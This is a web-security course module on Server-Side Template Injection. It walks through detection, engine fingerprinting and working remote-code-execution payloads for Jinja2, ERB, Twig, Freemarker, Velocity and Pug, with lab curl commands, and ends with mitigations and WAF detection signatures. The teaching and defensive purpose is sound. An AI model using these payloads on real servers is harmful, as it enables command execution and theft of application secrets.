# Server-Side Template Injection (SSTI)

Course: WEB-200 (Web Attacks with Kali Linux) · Module 09 · Level 200 (OSWA)

> Template engines turn a template plus some data into a finished page: `Hello {{ name }}` + `{name:
> "Alex"}` becomes `Hello Alex`. The engine is a small programming language, and the template is its
> *source code*. Server-Side Template Injection happens when user input is pasted into that source
> **before** the engine parses it — so the attacker is no longer supplying data to a template, they are
> writing template code that the server compiles and runs. That single fact separates SSTI from XSS:
> XSS runs attacker JavaScript in the victim's browser; SSTI runs attacker expressions in the engine's
> process on the server, and in most engines that is a short road from arithmetic (`{{7*7}}`) to the
> object graph of the host language and then to operating-system commands. This module teaches the
> methodology end to end — **detect** that input reaches a template, **fingerprint** which engine it
> is, **confirm** expression evaluation, **traverse** the language's object hierarchy to reach
> dangerous modules, and finally **execute commands** — with **Jinja2** (Python/Flask) as the primary
> worked example and **ERB** (Ruby) for contrast. Every exploit runs against the local Docker lab you
> own, and the module ends with how to design templates that cannot be injected.

## Learning objectives

By the end of this module you can:

1. Explain what a template engine does and why **mixing user input into the template string** (rather
   than passing it as a bound variable) creates SSTI, and articulate how that differs from reflected
   XSS in *where* and *as what* the attacker-controlled text executes.
2. **Detect** a candidate SSTI sink using a polyglot probe (`${{<%[%'"}}%\`) and interpret the error or
   reflection it produces.
3. **Fingerprint** the underlying engine using evaluation differentials — `{{7*7}}` vs `${7*7}` vs
   `<%= 7*7 %>` vs `#{7*7}` — and a decision tree across Jinja2, Twig, Freemarker, Velocity, ERB,
   Handlebars and Pug.
4. Build an exploit in stages against **Jinja2**: expression evaluation → **object/class traversal**
   through the Python object graph → reaching `os`/`subprocess` → **command execution**, and read a
   planted server-side secret from Flask's `config` object along the way.
5. Reproduce the same staged thinking against a **second engine (ERB)** to show that the methodology is
   engine-independent even though the exact payloads are not.
6. Apply **detection and mitigation**: logic-less or sandboxed templates, never passing user input as
   template source, input allowlisting, engine sandbox modes, WAF signatures and log patterns.

## Background

### A template engine is an interpreter

A template engine exists to keep presentation (HTML) separate from data. You write a template with
placeholders and control structures, and at render time the engine substitutes real values:

```
template:  "<h1>Hello {{ user.name }}</h1>{% if user.admin %}<p>Admin</p>{% endif %}"
context:   { user: { name: "Alex", admin: false } }
output:    "<h1>Hello Alex</h1>"
```

The crucial detail: the template is **parsed and compiled** into executable code, and the placeholder
language (`{{ ... }}`, `{% ... %}`) is a real expression language — it can do arithmetic, call methods,
index objects, iterate. The *context* is the data; the *template* is the program. Used correctly, user
data only ever enters as context, as a bound variable the engine will HTML-escape:

```python
# SAFE: 'name' is passed as data to a fixed template.
render_template_string("<h1>Hello {{ name }}</h1>", name=user_input)
```

Here `user_input` is a value. If the user sends `{{7*7}}` as their name, the output is the literal
string `Hello {{7*7}}` — the engine already finished parsing the fixed template and treats the value as
inert text.

### How the bug is actually introduced

SSTI appears when a developer builds the template string itself out of user input — usually to
"personalise" a message, email, error page, or report — and then renders that string:

```python
# VULNERABLE: user_input is concatenated INTO the template source.
render_template_string("<h1>Hello " + user_input + "</h1>")
#            ... or, just as common, the same mistake with an f-string / % / .format():
render_template_string(f"<h1>Hello {user_input}</h1>")
```

Now if the user sends `{{7*7}}`, that text is present when the engine *parses* the template, so it
becomes part of the program. The engine evaluates `7*7` and the page shows `Hello 49`. The user has
supplied **code**, not data. Any feature that constructs template source from untrusted input is a
candidate: user-editable email/notification templates, "white-label" theming, subjects/bodies with
`{placeholders}`, wiki/markdown macros, and framework anti-patterns like putting user input in a
`flash()` message or an exception string that is later rendered.

### SSTI vs XSS — the distinction that matters

They look similar (both are "my input came back and did something"), but they are different
vulnerabilities with different blast radius:

| | Reflected XSS | SSTI |
|---|---|---|
| Where it executes | Victim's **browser** | The **server** process |
| What executes | JavaScript, in the page's origin | The template expression language → the host language (Python, Ruby, Java…) |
| Typical impact | Session theft, UI redress, acting as the victim | Read server files/secrets, often **remote code execution** |
| Telltale probe | `<script>`, `"><img onerror>` reflected unencoded | `{{7*7}}` returns `49`, not the literal text |

The practical test that separates them: if `{{7*7}}` (or the engine-appropriate variant) comes back as
`49`, the server *computed* it — that is SSTI. If `<script>alert(1)</script>` runs in your browser but
`{{7*7}}` comes back verbatim, you have XSS, not SSTI. The two can coexist (a reflected value that is
both rendered server-side as a template and sent to the browser), so probe for both.

### The exploitation staircase

Against almost every engine, exploitation climbs the same staircase. The rungs are engine-independent;
only the syntax on each rung changes:

```
  1. DETECT        input reaches a template parser (polyglot probe breaks/leaks)
         |
  2. FINGERPRINT   which engine?  (7*7 differentials + error strings)
         |
  3. EVALUATE      confirm the engine runs expressions   ({{7*7}} -> 49)
         |
  4. TRAVERSE      walk the host language's object graph from an object you
                   already have, up to a module that can touch the OS
         |
  5. ESCAPE/REACH  get to os / subprocess / Runtime / File from inside the
                   template sandbox (or escape the sandbox)
         |
  6. EXECUTE       run a command; read the planted flag file
```

Rungs 1-3 are reconnaissance and are low-risk to perform. Rungs 4-6 are where impact lives and where a
real assessment stops at proof (reading a benign file, running `id`) rather than causing harm. In this
lab you take it all the way to reading a planted flag, inside a container you own.

## Technique walkthroughs

### 1. Detect: the polyglot probe

You rarely know up front whether a field is a template sink. Send one string that is hostile to *every*
common template syntax at once and watch what happens:

```
${{<%[%'"}}%\
```

Each fragment targets a different family: `${...}` (Freemarker/Velocity/Thymeleaf-style, JSP EL),
`{{...}}` (Jinja2/Twig/Handlebars/Angular), `<%...%>` (ERB/EJP/ASP), `%{...}` (OGNL/Struts), and the
stray `'"}}%\` tends to create an unbalanced expression. Three outcomes are informative:

- **A 500 / template error** (a stack trace naming `jinja2`, `twig`, `freemarker`, `erb`, etc.) — the
  parser choked on your broken expression. Strong SSTI signal, and the engine often names itself.
- **Partial reflection** — some fragments are stripped or transformed while others pass. That shows the
  input is being parsed, not merely echoed.
- **Verbatim reflection** of the whole string — more likely plain reflection/XSS, not SSTI. Move to the
  arithmetic differential to be sure.

Because the probe is deliberately malformed, a clean echo and a crash mean different things; both are
more useful than a field that silently accepts and ignores the input.

### 2. Fingerprint: evaluation differentials

Once you suspect a template sink, fingerprint it by what *delimiters* evaluate and how simple
operations behave. The canonical first move is the arithmetic differential:

| You send | Engine evaluates it if output is | Rules in |
|---|---|---|
| `{{7*7}}` | `49` | Jinja2, Twig, Handlebars(no—see below), Nunjucks |
| `${7*7}` | `49` | Freemarker, (Velocity uses `#set`), Thymeleaf, JSP EL |
| `<%= 7*7 %>` | `49` | ERB, EJS, ASP |
| `#{7*7}` | `49` | Pug (Jade), some Ruby string contexts |
| `{7*7}` or `*{7*7}` | `49` | a few niche/Angular-ish contexts |

The `{{7*7}}` family is shared by several engines, so you need a **second** differential to split them.
A classic one is string multiplication, which Python allows but PHP/Java do not:

- `{{7*'7'}}` → `7777777` ⇒ **Jinja2** (Python: `int * str` repeats the string).
- `{{7*'7'}}` → `49` ⇒ **Twig** (PHP coerces `'7'` to `7`).
- `${7*7}` → `49` with Java-style error strings elsewhere ⇒ **Freemarker/Velocity** (tell them apart by
  `<#list>` vs `#foreach`).
- `<%= 7*7 %>` → `49`, and `<%= 7*'7' %>` raises a Ruby `String can't be coerced` error ⇒ **ERB**.

Handlebars and Pug deserve a note: **Handlebars** is deliberately *logic-less* — `{{7*7}}` does **not**
evaluate; it looks up a helper/property called `7*7` and usually returns empty. You confirm Handlebars
by triggering its parser with something like `{{#with "s"}}...{{/with}}` and watching for a
Handlebars-specific error. **Pug** evaluates JavaScript in interpolations (`#{7*7}` → `49`) and in
unbuffered code blocks.

A compact decision tree:

```
{{7*7}} == 49 ?
├─ yes → {{7*'7'}} == 7777777 ? ── yes → Jinja2 (Python)
│                              └─ no (==49) → Twig (PHP)   [confirm: {{_self}} / {{dump()}}]
│        (empty / helper error) ──────────→ Handlebars (logic-less)
├─ ${7*7} == 49 ? ── yes → Freemarker or Velocity
│                         ├─ <#assign>/<#list> accepted → Freemarker
│                         └─ #set()/#foreach accepted   → Velocity
├─ <%= 7*7 %> == 49 ? ── yes → ERB / EJS   (ERB: Ruby errors; EJS: JS errors)
└─ #{7*7} == 49 ?  ──── yes → Pug (JavaScript)
```

Error-string fingerprints are the confirming evidence: `jinja2.exceptions`, `TemplateSyntaxError`
(Jinja2/Twig both, but the module path differs), `freemarker.core`, `org.apache.velocity`,
`(erb):N:in` and `NameError`/`NoMethodError` (ERB/Ruby), `Handlebars: Parse error`.

### 3. Jinja2 (primary): evaluate → traverse → reach os → execute

Jinja2 is the Python template engine used by Flask. In Flask, a vulnerable sink is almost always
`render_template_string()` fed a string built from user input. The lab's Jinja app does exactly this at
`/greet?name=`.

**Rung 3 — evaluate.** Confirm the engine runs expressions and that it is Python:

```
{{7*7}}        -> 49
{{7*'7'}}      -> 7777777     (Python int*str ⇒ Jinja2 confirmed)
{{ config }}   -> <Config {...}>   (Flask: 'config' is in the template context)
```

That last probe is a Flask freebie. The `config` object is exposed to every template, so in a Flask
SSTI you can often read application secrets with no object traversal at all:

```
{{ config }}                 -> dumps the whole config mapping
{{ config['SECRET_KEY'] }}   -> the Flask signing key
{{ config['LAB_SECRET'] }}   -> any custom key the app stored in config  (the lab's planted secret)
```

**Rung 4 — traverse the object graph.** To reach the operating system you climb from any Python object
you already have up to a module that imports `os`. The classic, version-explicit route uses the method
resolution order and subclass list of `object`:

```
{{ ''.__class__ }}                 -> <class 'str'>
{{ ''.__class__.__mro__ }}         -> (str, object)
{{ ''.__class__.__mro__[1] }}      -> <class 'object'>     (the base of everything)
{{ ''.__class__.__mro__[1].__subclasses__() }}
                                   -> [ ...every loaded class... ]
```

That last list contains classes such as `subprocess.Popen`, `os._wrap_close`, or
`warnings.catch_warnings`, whose `__init__.__globals__` exposes the `os`/`subprocess` modules. The
catch: the **index** of a useful class varies by Python build and loaded modules, so the index-based
payload (`...__subclasses__()[396]...`) is brittle. In an assessment you *find* the index at runtime
rather than hardcode it (see the answers for a short finder). This teaches the mechanism and is worth
doing once by hand.

**The robust shortcut — a global whose module imports `os`.** Jinja2 ships global helpers (`cycler`,
`lipsum`, `joiner`, `namespace`) that live in `jinja2.utils`, a module that does `import os`. Their
`__globals__` therefore hands you `os` directly, with no index to guess:

```
{{ cycler.__init__.__globals__.os }}          -> <module 'os' ...>
{{ lipsum.__globals__.os }}                    -> <module 'os' ...>   (equivalent route)
```

**Rung 5/6 — reach os and execute.** With `os` in hand, run a command and read its output:

```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
      -> uid=0(root) gid=0(root) ...

{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
      -> JINJA-LAB{...}         (the planted flag — the lab objective)
```

`os.popen(cmd).read()` is the most reliable one-liner because it returns the command's stdout straight
into the rendered page. Equivalent gadgets you will see in the wild:
`{{ ''.__class__.__mro__[1].__subclasses__()[IDX]('id',shell=True,stdout=-1).communicate() }}` (direct
`subprocess.Popen`) and `{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}`
(reaching `__builtins__` to re-import). Different roads, same destination: get a module that can touch
the OS, then call it.

**The whole chain, as sent on the wire (URL-encoded):**

```bash
# evaluate
curl -s 'http://127.0.0.1:8090/greet?name={{7*7}}'
# fingerprint Python
curl -s 'http://127.0.0.1:8090/greet?name={{7*%277%27}}'          # {{7*'7'}} -> 7777777
# read the Flask config secret
curl -s 'http://127.0.0.1:8090/greet?name={{config%5B%27LAB_SECRET%27%5D}}'
# RCE: read the flag
curl -s "http://127.0.0.1:8090/greet?name={{cycler.__init__.__globals__.os.popen('cat%20/flag.txt').read()}}"
```

> **A note on Jinja2's sandbox.** Jinja2 ships a `SandboxedEnvironment` that blocks access to
> underscore/dunder attributes and unsafe callables — the very attributes the gadgets above use. Flask's
> *default* environment is **not** sandboxed, which is why the lab's Flask app is exploitable. The
> mitigation section returns to this: the sandbox is a mitigation for *rendering untrusted templates*,
> not a licence to do it casually (sandbox escapes have existed), and it is no substitute for simply not
> building templates from user input.

### 4. ERB (contrast): a different language, the same staircase

ERB (Embedded Ruby) renders Ruby inside `<%= %>` (output) and `<% %>` (statement) tags. SSTI happens
the same way: user input is concatenated into the template string before `ERB.new(src).result` runs it.
The lab's Ruby service does this at `/greet?name=`.

```
<%= 7*7 %>                 -> 49                (evaluate; ERB confirmed by Ruby error on {{7*7}})
<%= 7*'7' %>               -> error: String can't be coerced into Integer   (⇒ Ruby, not PHP/Python)
<%= LAB_SECRET %>          -> ERB-LAB{...}      (read a Ruby constant the app defined — the secret)
```

Ruby reaches the OS with far less traversal than Python — the shell is a first-class language feature:

```
<%= `id` %>                -> uid=... (backticks run a command, return stdout)
<%= system('id') %>        -> runs id (returns true/false; output goes to the server's stdout)
<%= IO.popen('cat /flag.txt').read %>   -> ERB-LAB{...}    (the planted flag)
<%= File.read('/flag.txt') %>           -> ERB-LAB{...}    (no command needed — direct file read)
```

The contrast is the lesson: Jinja2 forced you to climb the Python object graph to find `os`; ERB handed
you command execution with a backtick. The staircase (detect → fingerprint → evaluate → reach the
language's "run a command" primitive → execute) is identical. Only the rungs are spelled differently.

### 5. The other engines in one pass

You will meet these on assessments; know how each spells the first few rungs.

- **Twig (PHP, Symfony).** `{{7*7}}`→49 and `{{7*'7'}}`→49 (PHP coercion) separates it from Jinja2.
  `{{_self}}` and `{{dump()}}` confirm Twig. RCE historically via `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` on older Twig, or filter gadgets like `{{['id']|filter('system')}}` depending on version/config.
- **Freemarker (Java).** `${7*7}`→49. RCE gadget:
  `${"freemarker.template.utility.Execute"?new()("id")}` (when `Execute` is resolvable) or via
  `ObjectConstructor`/`JythonRuntime`. Confirm with `<#assign>`/`<#list>` syntax.
- **Velocity (Java).** Uses `#set($x=...)` and `#foreach`. RCE via the class-loader chain:
  `#set($e="")$e.getClass().forName("java.lang.Runtime")...exec("id")`.
- **Handlebars (Node, logic-less).** `{{7*7}}` does *not* evaluate. Exploitation (when a vulnerable
  version/helper is present) abuses the compiler's `require`/prototype reachability, not arithmetic.
- **Pug (Node).** `#{7*7}`→49; interpolations and unbuffered code run JavaScript, so RCE goes through
  `global.process.mainModule.require('child_process').execSync('id')`.

The point of memorising the first rung for each is speed: one differential and one error string usually
collapses the whole decision tree.

## Tools reference

SSTI discovery and exploitation is mostly manual probing plus a browser/proxy; these are the tools that
speed it up.

| Tool | Use | One-line example |
|---|---|---|
| `curl` | Send probes and read raw responses from the CLI | `curl -s 'http://127.0.0.1:8090/greet?name={{7*7}}'` |
| **Burp Suite** (Repeater/Intruder) | Iterate payloads on one request; URL-encode cleanly; diff responses | Send the `/greet` request to Repeater, edit `name`, resend |
| **tplmap** | Automated SSTI detection + exploitation across engines (research/CTF; noisy) | `python tplmap.py -u 'http://127.0.0.1:8090/greet?name=*'` |
| **SSTImap** | Maintained tplmap successor; engine detection + shells | `python sstimap.py -u 'http://127.0.0.1:8090/greet?name=INJECT'` |
| **PayloadsAllTheThings (SSTI)** | Reference payload sets per engine | lookup table, not a runnable tool |
| Python one-liner | Find a usable subclass index at runtime for the MRO gadget | see `answers/` |

Use automated tools to *confirm and classify* quickly, but on the OSWA you must be able to do rungs
1-6 by hand — the exam rewards understanding the gadget, not running a scanner. URL-encode payloads
(`{` `}` `'` space) when sending via the address bar or `curl`; Burp Repeater's "URL-encode as you
type" (Ctrl-U on a selection) saves grief.

## Common pitfalls

- **Confusing SSTI with XSS.** A reflected `{{7*7}}` that comes back *verbatim* is not SSTI. Require the
  server to have *computed* `49` before you claim it.
- **Testing the wrong delimiter and declaring "not vulnerable".** `{{7*7}}` returning the literal text
  does not rule out SSTI — try `${7*7}`, `<%= 7*7 %>`, `#{7*7}` before giving up. The field may use a
  non-`{{ }}` engine.
- **Hardcoding a subclass index.** `__subclasses__()[396]` works on the author's machine and nowhere
  else. Enumerate the list and locate the class by name at runtime, or use a `__globals__`-based gadget
  that needs no index.
- **Assuming the Flask `config` secret means RCE.** Reading `config` is information disclosure; it does
  not by itself prove code execution. Demonstrate both separately.
- **Forgetting encoding.** Un-encoded `{`, spaces and quotes get mangled by the browser/proxy/WSGI
  layer and your payload "mysteriously" fails. Encode, and check the *raw* response, not the rendered
  DOM.
- **Breaking the app in production-like targets.** `os.popen('rm ...')` or fork bombs are off-limits on
  real engagements; prove impact with `id`, `hostname`, or reading one benign file. The lab is where you
  run destructive commands safely.
- **Blind SSTI.** If output is not reflected (e.g. the template renders into a PDF or an email), you may
  get *no* `49` back. Detect via timing (`{{ cycler.__init__.__globals__.os.popen('sleep 5').read() }}`)
  or out-of-band interaction instead of reflected output.

## Detection and mitigation

SSTI is, at root, one mistake — **letting user input become part of the template source** — so the
primary fix is structural, and everything else is defence in depth.

### Design: never build templates from user input

- **Pass user input as data, never as template.** The correct pattern is a fixed template plus bound
  variables: `render_template("greet.html", name=user_input)` or `render_template_string("Hello {{ name
  }}", name=user_input)`. The template string must be a **constant in the source code**, never
  concatenated/`f`-string/`.format()`-ed from a request value. The same rule applies to
  `Template(...).render()` in Jinja2, `new Twig_Template`, `ERB.new(src)`, `freemarker Template`, etc.
- **Do not put user input in flash messages, exception text, or log lines that are later rendered as
  templates.** This is the sneaky path to SSTI in frameworks — the input looks like a harmless string
  and only becomes template source much later.
- **If users genuinely must supply templates** (white-label email, report builders), treat that as a
  high-risk feature: use a **logic-less engine** (Handlebars/Mustache) that has no expression language
  to abuse, or a **sandboxed environment** with a strict allowlist of variables and no attribute/dunder
  access — and still isolate the renderer (see below).

### Engine-level controls

- **Jinja2:** render untrusted templates only in `jinja2.sandbox.SandboxedEnvironment`, which blocks
  `_`-prefixed attributes and unsafe callables. Know its limits — sandbox escapes have been found and
  patched; keep Jinja2 current. In Flask, keep developer-supplied templates and user *data* strictly
  separated; never feed request data to `render_template_string`.
- **Twig:** use the `SandboxSecurityPolicy` (allowlisted tags/filters/methods) when rendering user
  templates; avoid exposing `_self`.
- **Freemarker:** set `TemplateClassResolver.SAFER_RESOLVER` (or `ALLOWS_NOTHING_RESOLVER`) to block
  `?new`/`Execute`/class resolution; disable `new` built-in.
- **Velocity:** use `SecureUberspector` and restrict the context; do not expose objects with
  `getClass()` reachability.
- **ERB:** do not render untrusted ERB at all — Ruby's `$SAFE`/taint model is removed in modern Ruby and
  was never a real sandbox. If dynamic text is needed, use a data-only formatter, not ERB.
- **Handlebars/Mustache (logic-less):** prefer these when users supply templates; they expose no
  arithmetic/attribute language, removing most of the staircase (keep the library patched for the
  prototype-pollution class of bugs).

### Isolation and monitoring

- **Allowlist/validate input** that reaches any template-adjacent sink: if a "name" field only needs
  letters, reject `{`, `}`, `<`, `%`, `$`, `#`. This is defence in depth, not a primary control — do not
  rely on blocklists, which are routinely bypassed (`{%...%}` vs `{{...}}`, encoding, nesting).
- **Run the renderer with least privilege**, in a container/namespace with a read-only filesystem, no
  outbound network, a non-root user, and seccomp limiting `execve`. Then even successful SSTI yields
  little: there is no secret to read and no command to usefully run.
- **WAF signatures.** Flag the differential probes and gadget fragments in request parameters:
  `{{` immediately around arithmetic/operators, `__class__`, `__mro__`, `__subclasses__`,
  `__globals__`, `__builtins__`, `cycler.__init__`, `lipsum.__globals__`, `self.env`, `getClass(`,
  `freemarker.template.utility.Execute`, `Runtime.getRuntime`, `child_process`, `<%=` with backticks or
  `system(`/`IO.popen`/`File.read`. Treat these as high-signal in parameters that feed rendering.
- **Log patterns to hunt for.** Template-engine exceptions in application logs
  (`jinja2.exceptions.*`, `TemplateSyntaxError`, `freemarker.core.*`, `(erb):` tracebacks) spiking from
  one client or endpoint; requests to a rendering endpoint containing dunder attributes or `7*7`-style
  payloads; the renderer process spawning a shell (`python`→`sh -c`, `ruby`→`sh`), which an EDR/auditd
  rule (`execve` with a child shell under the web process) catches even when the HTTP layer missed the
  payload.
- **Response-content check.** A simple canary: if a response reflects a value that was *not* in the
  context and equals the computed result of a user-supplied arithmetic expression, the template engine
  evaluated user input — alert on it in staging.

## Key takeaways

1. A template is a program and the engine is its interpreter; SSTI is "the attacker got to write part
   of the program" because user input was concatenated into the **template source** instead of passed
   as **data**.
2. SSTI executes on the **server**, in the host language — that is why it so often reaches RCE, unlike
   XSS which executes in the browser.
3. Methodology is fixed: **detect → fingerprint → evaluate → traverse → reach OS → execute.** Learn the
   first-rung differential (`{{7*7}}`/`${7*7}`/`<%=7*7%>`/`#{7*7}`) and one confirming error string per
   engine.
4. In **Jinja2/Flask**, `{{config}}` leaks secrets for free, and `{{ cycler.__init__.__globals__.os.popen('cmd').read() }}`
   gives index-free RCE because Jinja's globals live in a module that imports `os`.
5. **ERB** shows the methodology is engine-agnostic: the same staircase, but Ruby's backticks hand you
   command execution without the object-graph climb.
6. The fix is structural — **never build templates from user input.** Sandboxes, logic-less engines,
   allowlists, least-privilege isolation and WAF/log monitoring are defence in depth layered on top.

## Further reading

- OWASP, "Server-Side Template Injection" (Web Security Testing Guide, WSTG-INPV-18) and the OWASP SSTI
  cheat/testing pages.
- OWASP Top 10 2021 **A03: Injection** (SSTI is an injection class).
- PortSwigger Web Security Academy, "Server-side template injection" topic and labs.
- James Kettle (PortSwigger), "Server-Side Template Injection: RCE for the Modern Web App"
  (Black Hat USA 2015) — the paper that formalised the detect/identify/exploit methodology.
- Jinja2 documentation: the `jinja2.sandbox.SandboxedEnvironment` and the Template Designer
  Documentation (expressions, globals).
- Flask documentation: Templates / `render_template_string` and the security notes on autoescaping.
- Twig documentation: the Sandbox extension and `SecurityPolicy`.
- Apache FreeMarker manual: "Configuring security" and `TemplateClassResolver`.
- MITRE: **CWE-1336** "Improper Neutralization of Special Elements Used in a Template Engine" (and the
  broader **CWE-94** Code Injection); ATT&CK **T1190** Exploit Public-Facing Application.
- PayloadsAllTheThings — "Server Side Template Injection" directory (per-engine payload reference).
